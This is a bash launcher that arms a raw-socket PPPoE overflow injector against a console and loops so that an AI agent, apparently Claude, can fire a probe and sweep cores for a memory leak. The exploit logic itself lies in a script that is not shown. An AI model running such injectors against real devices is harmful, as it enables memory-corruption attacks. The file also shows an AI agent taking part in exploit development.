#!/usr/bin/env bash
# Arm the N1/PPPoE overflow injector with full logging so the console-side
# probe run is diagnosable. Run under sudo; it blocks on the UDP signal, then
# Claude fires n1_probe.lua which triggers the overflow.
#
# Usage:  sudo ./fire_n1.sh [PIN_CORE]
#   PIN_CORE (optional) is recorded in the log only, so the log name matches the
#   probe's PIN_CORE for the adjacency sweep. The injector itself always pins CPU0.
set -u

cd "$(dirname "$0")"                 # pppoe/
IFACE="${IFACE:-eno1}"
PORT="${PORT:-9999}"
M_TAIL="${M_TAIL:-60}"               # 254-zone big-smear leak variant (adjacency detect)
LEAK_BUF1="${LEAK_BUF1:-0x7f}"
PIN="${PIN:-2000}"
CORE_TAG="${1:-0}"                    # label only, for log filename

if [[ $EUID -ne 0 ]]; then
  echo "need root (raw sockets). re-run: sudo $0 ${1:-}" >&2
  exit 1
fi

mkdir -p logs
TS="$(date +%Y%m%d-%H%M%S)"
LOG="logs/n1_inject-core${CORE_TAG}-${TS}.log"
LATEST="/tmp/n1_inject.log"          # stable path Claude reads

echo "[fire_n1] iface=$IFACE port=$PORT m_tail=$M_TAIL leak_buf1=$LEAK_BUF1 pin=$PIN core_tag=$CORE_TAG" | tee "$LOG"
echo "[fire_n1] log -> $LOG  (also $LATEST)" | tee -a "$LOG"
echo "[fire_n1] waiting for console link + UDP signal; Claude fires the probe once you see 'waiting for webview UDP signal'" | tee -a "$LOG"
echo "---" | tee -a "$LOG"

# LOOP=1 (default): re-arm after each fire so Claude can sweep cores against one
# invocation. Each iteration blocks on the UDP signal, fires once, then re-arms.
# Ctrl-C to stop. LOOP=0 for a single shot.
LOOP="${LOOP:-1}"
iter=0
while :; do
  iter=$((iter+1))
  : > "$LATEST"   # fresh stable log per iteration so Claude reads only this fire
  echo "=== iter $iter (waiting for signal) ===" | tee -a "$LOG" >> "$LATEST"
  # tee to both the timestamped per-run log (append) and the stable path (per-iter).
  stdbuf -oL -eL python3 -u leak.py \
    --inject --wait-udp "$PORT" \
    --m-tail "$M_TAIL" --leak-buf1 "$LEAK_BUF1" --pin "$PIN" \
    --iface "$IFACE" 2>&1 | tee -a "$LOG" | tee -a "$LATEST"
  echo "--- iter $iter done ---" | tee -a "$LOG" | tee -a "$LATEST"
  [[ "$LOOP" == "1" ]] || break
done

echo "---" | tee -a "$LOG"
echo "[fire_n1] injector exited. full log: $LOG" | tee -a "$LOG"
